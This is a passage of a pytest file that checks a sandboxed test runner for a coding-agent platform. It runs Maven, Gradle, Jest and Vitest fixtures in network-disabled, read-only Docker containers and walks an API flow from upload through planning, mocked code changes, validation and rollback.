        mgr = SandboxManager(allowed_workspace_root=tmp_path)
        analyzer = ResultAnalyzer()
        gate = QualityGate()

        res_ok = mgr.run(mvn_pass, ALLOWED_COMMANDS[TestFramework.MAVEN], TestFramework.MAVEN, timeout_seconds=45)
        assert res_ok.exit_code == 0, f"Maven pass run failed:\n{res_ok.stdout}\n{res_ok.stderr}"
        assert not (mvn_pass / "target").exists()  # read-only workspace kept clean
        parsed_ok = analyzer.analyze(TestFramework.MAVEN, res_ok.stdout, res_ok.stderr, res_ok.exit_code)
        assert parsed_ok.passed == 1 and parsed_ok.failed == 0 and parsed_ok.is_complete is True
        assert gate.evaluate(parsed_ok, res_ok.exit_code, False, TestFramework.MAVEN, ExecutionStatus.COMPLETED) == QualityGateDecision.PASSED

        res_bad = mgr.run(mvn_fail, ALLOWED_COMMANDS[TestFramework.MAVEN], TestFramework.MAVEN, timeout_seconds=45)
        assert res_bad.exit_code != 0
        parsed_bad = analyzer.analyze(TestFramework.MAVEN, res_bad.stdout, res_bad.stderr, res_bad.exit_code)
        assert parsed_bad.failed == 1 and parsed_bad.passed == 0
        assert gate.evaluate(parsed_bad, res_bad.exit_code, False, TestFramework.MAVEN, ExecutionStatus.COMPLETED) == QualityGateDecision.FAILED

        # Mixed pass/fail class workspace: verify Surefire 3.2.5 per-class + aggregate is not double-counted
        mvn_mixed = tmp_path / "mvn_mixed"
        (mvn_mixed / "src" / "test" / "java").mkdir(parents=True)
        (mvn_mixed / "pom.xml").write_text(pom_xml, encoding="utf-8")
        (mvn_mixed / "src" / "test" / "java" / "CalcTest.java").write_text(
            "import org.junit.jupiter.api.Test;\n"
            "import static org.junit.jupiter.api.Assertions.assertEquals;\n"
            "public class CalcTest { @Test void adds() { assertEquals(4, 2 + 2); } }\n",
            encoding="utf-8",
        )
        (mvn_mixed / "src" / "test" / "java" / "FailTest.java").write_text(
            "import org.junit.jupiter.api.Test;\n"
            "import static org.junit.jupiter.api.Assertions.assertEquals;\n"
            "public class FailTest { @Test void broken() { assertEquals(5, 2 + 2); } }\n",
            encoding="utf-8",
        )
        res_mix = mgr.run(mvn_mixed, ALLOWED_COMMANDS[TestFramework.MAVEN], TestFramework.MAVEN, timeout_seconds=45)
        assert res_mix.exit_code != 0
        parsed_mix = analyzer.analyze(TestFramework.MAVEN, res_mix.stdout, res_mix.stderr, res_mix.exit_code)
        assert parsed_mix.passed == 1
        assert parsed_mix.failed == 1
        assert (parsed_mix.passed + parsed_mix.failed + parsed_mix.errors + parsed_mix.skipped) == 2
        assert parsed_mix.is_complete is True
        assert gate.evaluate(parsed_mix, res_mix.exit_code, False, TestFramework.MAVEN, ExecutionStatus.COMPLETED) == QualityGateDecision.FAILED

    @pytest.mark.skipif(not DOCKER_AVAILABLE, reason="Docker daemon is not running on this host.")
    def test_live_gradle_offline_runner_pass_and_fail(self, tmp_path):
        """Phase C: Verify devpilot/gradle-test-runner runs real JUnit 5 tests offline inside read-only sandbox."""
        build_gradle = (
            "plugins { id 'java' }\n"
            "repositories { mavenCentral() }\n"
            "dependencies {\n"
            "    testImplementation 'org.junit.jupiter:junit-jupiter:5.10.2'\n"
            "    testRuntimeOnly 'org.junit.platform:junit-platform-launcher'\n"
            "}\n"
            "test {\n"
            "    useJUnitPlatform()\n"
            "    testLogging { events 'passed', 'skipped', 'failed' }\n"
            "    afterSuite { desc, result -> if (!desc.parent) { println \"${result.testCount} tests completed, ${result.failedTestCount} failed\" } }\n"
            "}\n"
        )
        grd_pass = tmp_path / "grd_pass"
        (grd_pass / "src" / "test" / "java").mkdir(parents=True)
        (grd_pass / "build.gradle").write_text(build_gradle, encoding="utf-8")
        (grd_pass / "src" / "test" / "java" / "GrdOkTest.java").write_text(
            "import org.junit.jupiter.api.Test;\n"
            "import static org.junit.jupiter.api.Assertions.assertTrue;\n"
            "public class GrdOkTest { @Test void works() { assertTrue(5 > 2); } }\n",
            encoding="utf-8",
        )

        grd_fail = tmp_path / "grd_fail"
        (grd_fail / "src" / "test" / "java").mkdir(parents=True)
        (grd_fail / "build.gradle").write_text(build_gradle, encoding="utf-8")
        (grd_fail / "src" / "test" / "java" / "GrdFailTest.java").write_text(
            "import org.junit.jupiter.api.Test;\n"
            "import static org.junit.jupiter.api.Assertions.assertTrue;\n"
            "public class GrdFailTest { @Test void broken() { assertTrue(1 > 2); } }\n",
            encoding="utf-8",
        )

        mgr = SandboxManager(allowed_workspace_root=tmp_path)
        analyzer = ResultAnalyzer()
        gate = QualityGate()

        res_ok = mgr.run(grd_pass, ALLOWED_COMMANDS[TestFramework.GRADLE], TestFramework.GRADLE, timeout_seconds=60)
        assert res_ok.exit_code == 0, f"Gradle pass run failed:\n{res_ok.stdout}\n{res_ok.stderr}"
        assert not (grd_pass / ".gradle").exists()  # read-only workspace kept clean
        assert not (grd_pass / "build").exists()
        parsed_ok = analyzer.analyze(TestFramework.GRADLE, res_ok.stdout, res_ok.stderr, res_ok.exit_code)
        assert parsed_ok.passed == 1 and parsed_ok.failed == 0 and parsed_ok.is_complete is True
        assert gate.evaluate(parsed_ok, res_ok.exit_code, False, TestFramework.GRADLE, ExecutionStatus.COMPLETED) == QualityGateDecision.PASSED

        res_bad = mgr.run(grd_fail, ALLOWED_COMMANDS[TestFramework.GRADLE], TestFramework.GRADLE, timeout_seconds=60)
        assert res_bad.exit_code != 0
        parsed_bad = analyzer.analyze(TestFramework.GRADLE, res_bad.stdout, res_bad.stderr, res_bad.exit_code)
        assert parsed_bad.failed >= 1 and parsed_bad.is_complete is True
        assert gate.evaluate(parsed_bad, res_bad.exit_code, False, TestFramework.GRADLE, ExecutionStatus.COMPLETED) == QualityGateDecision.FAILED


class TestDay86Task4LiveDockerE2E:
    """Live Docker end-to-end verification for calculator workflow & dependency-blocked Testing Agent."""

    @pytest.mark.skipif(not DOCKER_AVAILABLE, reason="Docker daemon is not running on this host.")
    def test_live_calculator_e2e_testing_agent_dispatch_and_rollback(self):
        """Phase H (Live Docker): upload->index->plan->approve->execute(MODIFY+CREATE+Testing Agent)->validate(no dup)->rollback."""
        import io
        import json
        import shutil
        import zipfile
        from fastapi.testclient import TestClient
        from app.main import app
        from app.core.config import get_settings
        from app.schemas.planning_schema import PlannedTask
        from app.services.sandbox_manager import SandboxManager

        client = TestClient(app)
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
            zf.writestr(
                "calc.py",
                "def add(a: int, b: int) -> int:\n    return a + b\n",
            )
            zf.writestr("pytest.ini", "[pytest]\npythonpath = .\n")
            zf.writestr("requirements.txt", "pytest>=8.0.0\n")
        buf.seek(0)

        up = client.post(
            "/api/repository/upload",
            files={"file": ("live_calc.zip", buf, "application/zip")},
        )
        assert up.status_code == 201, up.text
        repo_id = up.json()["repository_id"]
        repo_dir = Path(get_settings().WORKSPACE_DIR) / repo_id

        try:
            assert client.post(f"/api/repository/{repo_id}/index").status_code == 200

            tasks = [
                PlannedTask(
                    task_id="TASK-01",
                    title="Inspect calculator",
                    description="Inspect calc.py",
                    assigned_agent="Code Analyst",
                    target_files=["calc.py"],
                    dependencies=[],
                    expected_outcome="Inspected",
                ),
                PlannedTask(
                    task_id="TASK-02",
                    title="Add divide function",
                    description="Modify calc.py to add divide(a, b).",
                    assigned_agent="Developer Agent",
                    target_files=["calc.py"],
                    dependencies=["TASK-01"],
                    expected_outcome="divide added",
                ),
                PlannedTask(
                    task_id="TASK-03",
                    title="Create calculator test suite",
                    description="Create missing tests/test_calc.py.",
                    assigned_agent="Developer Agent",
                    target_files=["tests/test_calc.py"],
                    dependencies=["TASK-02"],
                    expected_outcome="tests/test_calc.py created",
                ),
                PlannedTask(
                    task_id="TASK-04",
                    title="Run calculator tests in Docker",
                    description="Execute pytest test suite.",
                    assigned_agent="Testing Agent",
                    target_files=[],
                    dependencies=["TASK-02", "TASK-03"],
                    expected_outcome="Tests pass in Docker sandbox",
                ),
            ]

            with patch("app.agents.planning_agent.PlanningAgent.generate_plan", return_value=tasks):
                pl = client.post(
                    f"/api/planning/{repo_id}/plan",
                    json={"request": "Add divide function and pytest unit tests"},
                )
            assert pl.status_code == 201
            plan_id = pl.json()["plan_id"]
            assert client.post(f"/api/planning/{repo_id}/plan/{plan_id}/approve").status_code == 200

            llm_tasks_seen: List[str] = []

            def _mock_llm(prompt, **kwargs):
                if "Task: TASK-02 " in prompt:
                    llm_tasks_seen.append("TASK-02")
                    assert "calc.py: [EXISTS in workspace" in prompt
                    return json.dumps([{
                        "task_id": "TASK-02",
                        "change_type": "MODIFY",
                        "target_file": "calc.py",
                        "unified_diff": "--- a/calc.py\n+++ b/calc.py\n@@ -1,2 +1,5 @@\n def add(a: int, b: int) -> int:\n     return a + b\n+\n+def divide(a: float, b: float) -> float:\n+    return a / b\n",
                        "new_content": None,
                        "explanation": "Add divide function.",
                        "expected_result": "divide added",
                    }])
                if "Task: TASK-03 " in prompt:
                    llm_tasks_seen.append("TASK-03")
                    assert "tests/test_calc.py: [DOES NOT EXIST - use CREATE if creation is intended]" in prompt
                    return json.dumps([{
                        "task_id": "TASK-03",
                        "change_type": "CREATE",
                        "target_file": "tests/test_calc.py",
                        "unified_diff": "",
                        "new_content": (
                            "from calc import add, divide\n\n"
                            "def test_add():\n    assert add(2, 3) == 5\n\n"
                            "def test_divide():\n    assert divide(10, 2) == 5\n"
                        ),
                        "explanation": "Create missing tests/test_calc.py.",
                        "expected_result": "tests created",
                    }])
                return "Deterministic mocked summary."

            docker_runs = [0]
            orig_run = SandboxManager.run

            def _counting_run(self, *args, **kwargs):
                docker_runs[0] += 1
                return orig_run(self, *args, **kwargs)

            with patch("app.services.llm_service.LLMService.generate_response", side_effect=_mock_llm), \
                 patch.object(SandboxManager, "run", new=_counting_run):
                ex = client.post(
                    f"/api/execution/{repo_id}/plan/{plan_id}/execute",
                    json={"confirm_execution": True},
                )
                assert ex.status_code == 202, ex.text
                ex_data = ex.json()
                assert ex_data["status"] == "COMPLETED"
                assert llm_tasks_seen == ["TASK-02", "TASK-03"]
                exec_id = ex_data["execution_id"]
                assert docker_runs[0] == 1

                # Subsequent POST /validation/run reuses the planned-task result without duplicate container execution
                val = client.post(f"/api/validation/{repo_id}/{exec_id}/run")
                assert val.status_code == 202
                assert val.json()["quality_gate_decision"] == "PASSED"
                assert val.json()["parsed_result"]["passed"] == 2
                assert docker_runs[0] == 1

                # Report verified
                rep = client.get(f"/api/validation/{repo_id}/{exec_id}/report")
                assert rep.status_code == 200
                assert rep.json()["quality_gate_decision"] == "PASSED"

                # Rollback restores calc.py and removes tests/test_calc.py
                rb = client.post(f"/api/execution/{repo_id}/{exec_id}/rollback")
                assert rb.status_code == 200
                assert rb.json()["rollback_status"] == "ROLLED_BACK"
                exec_ws = repo_dir / "executions" / exec_id
                assert not (exec_ws / "tests" / "test_calc.py").exists()
                assert "divide" not in (exec_ws / "calc.py").read_text(encoding="utf-8")
        finally:
            shutil.rmtree(repo_dir, ignore_errors=True)


class TestDay86Task5LiveNodeRunner:
    """Phase I: Live Docker verification of devpilot/node-test-runner:20.15.0 (Node.js, Jest, Vitest)."""

    @pytest.mark.skipif(not DOCKER_AVAILABLE, reason="Docker daemon is not running on this host.")
    def test_live_node_runner_image_versions_and_security_invariants(self):
        """Phase I: Verify local devpilot/node-test-runner:20.15.0 architecture, pinned Jest/Vitest versions & runtime lock-down."""
        import docker
        import json as _json

        client = docker.from_env()
        img = client.images.get("devpilot/node-test-runner:20.15.0")
        assert img.attrs.get("Architecture") == "amd64"
        assert img.attrs.get("Os") == "linux"

        probe_cmd = (
            "node -e \""
            "const fs=require('fs');"
            "const pkg=(n)=>JSON.parse(fs.readFileSync('/opt/devpilot-node/node_modules/'+n+'/package.json','utf8')).version;"
            "const uid=process.getuid(), gid=process.getgid();"
            "const ci=process.env.CI, off=process.env.npm_config_offline;"
            "console.log(JSON.stringify({uid,gid,ci,off,jest:pkg('jest'),vitest:pkg('vitest'),ts:pkg('typescript'),tsjest:pkg('ts-jest')}));\""
        )
        container = client.containers.run(
            "devpilot/node-test-runner:20.15.0",
            command=["sh", "-c", probe_cmd],
            detach=True,
            auto_remove=False,
            network_disabled=True,
            network_mode="none",
            user="65534:65534",
            read_only=True,
            cap_drop=["ALL"],
            security_opt=["no-new-privileges:true"],
            mem_limit="512m",
            memswap_limit="512m",
            pids_limit=64,
        )
        try:
            wait_res = container.wait(timeout=15)
            assert wait_res.get("StatusCode") == 0
            out = container.logs(stdout=True, stderr=True)
        finally:
            container.remove(force=True)
        info = _json.loads(out.decode("utf-8").strip())
        assert info["uid"] == 65534 and info["gid"] == 65534
        assert info["ci"] == "true" and info["off"] == "true"
        assert info["jest"] == "29.7.0"
        assert info["vitest"] == "2.1.8"
        assert info["ts"] == "5.7.2"
        assert info["tsjest"] == "29.2.5"

    @pytest.mark.skipif(not DOCKER_AVAILABLE, reason="Docker daemon is not running on this host.")
    def test_live_jest_pass_and_mixed_fail_offline(self, tmp_path):
        """Phase I 3, 4: Real Jest pass & mixed pass/fail/skip fixtures inside read-only offline sandbox."""
        from app.agents.test_command_detector import TestCommandDetector

        detector = TestCommandDetector()
        analyzer = ResultAnalyzer()
        gate = QualityGate()
        mgr = SandboxManager(allowed_workspace_root=tmp_path)

        # Fixture 3: Jest passing
        j_pass = tmp_path / "jest_pass"
        j_pass.mkdir()
        (j_pass / "package.json").write_text('{"name":"jp","scripts":{"test":"jest"}}\n', encoding="utf-8")
        (j_pass / "jest.config.json").write_text('{"testEnvironment":"node"}\n', encoding="utf-8")
        (j_pass / "sum.test.js").write_text(
            "test('adds', () => expect(1 + 2).toBe(3));\n"
            "test('mult', () => expect(2 * 3).toBe(6));\n",
            encoding="utf-8",
        )
        fw_p, cmd_p = detector.detect(j_pass)
        assert fw_p == TestFramework.JEST
        res_p = mgr.run(j_pass, cmd_p, fw_p, timeout_seconds=45)
        assert res_p.exit_code == 0, f"Jest pass failed:\n{res_p.stdout}\n{res_p.stderr}"
        assert res_p.docker_image == "devpilot/node-test-runner:20.15.0"
        parsed_p = analyzer.analyze(fw_p, res_p.stdout, res_p.stderr, res_p.exit_code)
        assert parsed_p.passed == 2 and parsed_p.failed == 0 and parsed_p.is_complete is True
        assert gate.evaluate(parsed_p, res_p.exit_code, False, fw_p, ExecutionStatus.COMPLETED) == QualityGateDecision.PASSED

        # Fixture 4: Jest mixed passing/failing/skipped (must count individual Tests, not Suites)
        j_mix = tmp_path / "jest_mix"
        j_mix.mkdir()
        (j_mix / "package.json").write_text('{"name":"jm","devDependencies":{"jest":"29.7.0"}}\n', encoding="utf-8")
        (j_mix / "mix.test.js").write_text(
            "test('ok1', () => expect(1).toBe(1));\n"
            "test('ok2', () => expect(2).toBe(2));\n"
            "test('fail1', () => expect(2 + 2).toBe(5));\n"
            "test.skip('skip1', () => {});\n",
            encoding="utf-8",
        )
        fw_m, cmd_m = detector.detect(j_mix)
        assert fw_m == TestFramework.JEST
        res_m = mgr.run(j_mix, cmd_m, fw_m, timeout_seconds=45)
        assert res_m.exit_code != 0
        parsed_m = analyzer.analyze(fw_m, res_m.stdout, res_m.stderr, res_m.exit_code)
        assert parsed_m.passed == 2 and parsed_m.failed == 1 and parsed_m.skipped == 1
        assert (parsed_m.passed + parsed_m.failed + parsed_m.skipped) == 4
        assert gate.evaluate(parsed_m, res_m.exit_code, False, fw_m, ExecutionStatus.COMPLETED) == QualityGateDecision.FAILED

    @pytest.mark.skipif(not DOCKER_AVAILABLE, reason="Docker daemon is not running on this host.")
    def test_live_vitest_pass_ts_and_mixed_fail_and_missing_dep_and_cloning_e2e(self, tmp_path):
        """Phase I 5, 6, 7, 8: Real Vitest pass (TypeScript), mixed fail, missing offline dependency, and cloned config project."""
        from app.agents.test_command_detector import TestCommandDetector

        detector = TestCommandDetector()
        analyzer = ResultAnalyzer()
        gate = QualityGate()
        mgr = SandboxManager(allowed_workspace_root=tmp_path)

        # Fixture 5: Vitest TypeScript passing
        v_pass = tmp_path / "vitest_pass"
        v_pass.mkdir()
        (v_pass / "package.json").write_text('{"name":"vp","devDependencies":{"vitest":"2.1.8"}}\n', encoding="utf-8")
        (v_pass / "tsconfig.json").write_text('{"compilerOptions":{"strict":true}}\n', encoding="utf-8")
        (v_pass / "calc.test.ts").write_text(
            "import { describe, it, expect } from 'vitest';\n"
            "describe('calc', () => {\n"
            "  it('adds', () => expect(2 + 3).toBe(5));\n"
            "  it('subs', () => expect(7 - 4).toBe(3));\n"
            "});\n",
            encoding="utf-8",
        )
        fw_vp, cmd_vp = detector.detect(v_pass)
        assert fw_vp == TestFramework.VITEST
        res_vp = mgr.run(v_pass, cmd_vp, fw_vp, timeout_seconds=45)
        assert res_vp.exit_code == 0, f"Vitest TS pass failed:\n{res_vp.stdout}\n{res_vp.stderr}"
        assert not (v_pass / ".vite").exists()
        parsed_vp = analyzer.analyze(fw_vp, res_vp.stdout, res_vp.stderr, res_vp.exit_code)
        assert parsed_vp.passed == 2 and parsed_vp.failed == 0 and parsed_vp.is_complete is True
        assert gate.evaluate(parsed_vp, res_vp.exit_code, False, fw_vp, ExecutionStatus.COMPLETED) == QualityGateDecision.PASSED

        # Fixture 6: Vitest mixed pass/fail/skip across 2 test files (must count Tests=4, not Test Files=2)
        v_mix = tmp_path / "vitest_mix"
        v_mix.mkdir()
        (v_mix / "vitest.config.js").write_text("export default {};\n", encoding="utf-8")
        (v_mix / "a.test.js").write_text(
            "import { it, expect } from 'vitest';\n"
            "it('ok1', () => expect(1).toBe(1));\n"
            "it('ok2', () => expect(2).toBe(2));\n",
            encoding="utf-8",
        )
        (v_mix / "b.test.js").write_text(
            "import { it, expect } from 'vitest';\n"
            "it('bad1', () => expect(1).toBe(2));\n"
            "it.skip('skip1', () => {});\n",
            encoding="utf-8",
        )
        fw_vm, cmd_vm = detector.detect(v_mix)
        assert fw_vm == TestFramework.VITEST
        res_vm = mgr.run(v_mix, cmd_vm, fw_vm, timeout_seconds=45)
        assert res_vm.exit_code != 0
        parsed_vm = analyzer.analyze(fw_vm, res_vm.stdout, res_vm.stderr, res_vm.exit_code)
        assert parsed_vm.passed == 2 and parsed_vm.failed == 1 and parsed_vm.skipped == 1
        assert (parsed_vm.passed + parsed_vm.failed + parsed_vm.skipped) == 4
        assert gate.evaluate(parsed_vm, res_vm.exit_code, False, fw_vm, ExecutionStatus.COMPLETED) == QualityGateDecision.FAILED

        # Fixture 7: Missing unsupported offline dependency fails clearly offline
        missing_dep = tmp_path / "missing_dep"
        missing_dep.mkdir()
        (missing_dep / "package.json").write_text('{"name":"md","devDependencies":{"jest":"29.7.0"}}\n', encoding="utf-8")
        (missing_dep / "dep.test.js").write_text(
            "const unbundled = require('some-nonexistent-npm-pkg-xyz');\n"
            "test('uses missing pkg', () => expect(unbundled).toBeDefined());\n",
            encoding="utf-8",
        )
        fw_md, cmd_md = detector.detect(missing_dep)
        res_md = mgr.run(missing_dep, cmd_md, fw_md, timeout_seconds=30)
        assert res_md.exit_code != 0
        assert "Cannot find module" in (res_md.stdout + res_md.stderr)
        parsed_md = analyzer.analyze(fw_md, res_md.stdout, res_md.stderr, res_md.exit_code)
        assert gate.evaluate(parsed_md, res_md.exit_code, False, fw_md, ExecutionStatus.COMPLETED) == QualityGateDecision.FAILED

        # Fixture 8: Execution workspace cloning preserves package.json/tsconfig.json/jest.config.json -> runs real Jest!
        from app.agents.code_executor_agent import CodeExecutorAgent
        repo_src = tmp_path / "clone_src"
        repo_src.mkdir()
        (repo_src / "package.json").write_text(
            '{"name":"cloned","scripts":{"test":"jest"}}\n', encoding="utf-8"
        )
        (repo_src / "tsconfig.json").write_text('{"compilerOptions":{"target":"ES2022"}}\n', encoding="utf-8")
        (repo_src / "jest.config.json").write_text('{"testEnvironment":"node"}\n', encoding="utf-8")
        (repo_src / "code_index.json").write_text('{"internal":true}\n', encoding="utf-8")
        (repo_src / "cloned.test.js").write_text(
            "const cfg = require('./jest.config.json');\n"
            "test('cloned config readable', () => expect(cfg.testEnvironment).toBe('node'));\n",
            encoding="utf-8",
        )
        exec_ws = tmp_path / "cloned_exec"
        with patch(
            "app.agents.code_executor_agent.CodeExecutorAgent._get_execution_workspace",
            return_value=exec_ws,
        ):
            ws = CodeExecutorAgent()._create_execution_workspace("r", "e", repo_src)
        assert not (ws / "code_index.json").exists()
        fw_c, cmd_c = detector.detect(ws)
        assert fw_c == TestFramework.JEST
        res_c = mgr.run(ws, cmd_c, fw_c, timeout_seconds=45)
        assert res_c.exit_code == 0, f"Cloned project Jest failed:\n{res_c.stdout}\n{res_c.stderr}"
        parsed_c = analyzer.analyze(fw_c, res_c.stdout, res_c.stderr, res_c.exit_code)
        assert parsed_c.passed == 1 and parsed_c.is_complete is True
        assert gate.evaluate(parsed_c, res_c.exit_code, False, fw_c, ExecutionStatus.COMPLETED) == QualityGateDecision.PASSED
